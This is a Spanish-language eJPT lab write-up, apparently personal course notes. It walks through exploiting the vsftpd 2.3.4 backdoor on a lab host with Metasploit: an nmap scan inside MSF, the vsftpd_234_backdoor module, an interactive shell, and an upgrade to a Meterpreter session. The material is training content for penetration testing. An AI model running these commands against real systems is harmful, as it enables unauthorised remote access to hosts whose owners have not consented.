---
title: "FTP - Explotación con MSF"
aliases:
  - "FTP - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 FTP - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Vulnerable FTP Server](https://www.attackdefense.com/challengedetailsnoauth?cid=179)
> - IP objetivo: `192.80.80.3`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [vsftpd 2.3.4 - Backdoor Command Execution](https://www.exploit-db.com/exploits/49757)

```bash
ip -br -c a
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.80.80.3
setg RHOST 192.80.80.3
workspace -a vsftpd2.3.4
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sS -sV -O 192.80.80.3
```

![db_nmap -sS -sV -O 192.80.80.3](assets/image-20230416130726833.png)

```bash
analyze # error
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
info
# Description:
#   This module exploits a malicious backdoor that was added to the 
#   VSFTPD download archive. This backdoor was introduced into the 
#   vsftpd-2.3.4.tar.gz archive between June 30th 2011 and July 1st 2011 
#   according to the most recent information available. This backdoor 
#   was removed on July 3rd 2011.
options
run
```

```bash
/bin/bash -i
```

![Metasploit - exploit/unix/ftp/vsftpd_234_backdoor](assets/image-20230416131200154.png)

- Post-explotación: escalar de shell a `Meterpreter`

```bash
background
sessions
search shell_to_meterpreter
use post/multi/manage/shell_to_meterpreter
set SESSION 2
set LHOST eth1
run

sessions
sessions 3
```

![](assets/image-20230416131524452.png)

------
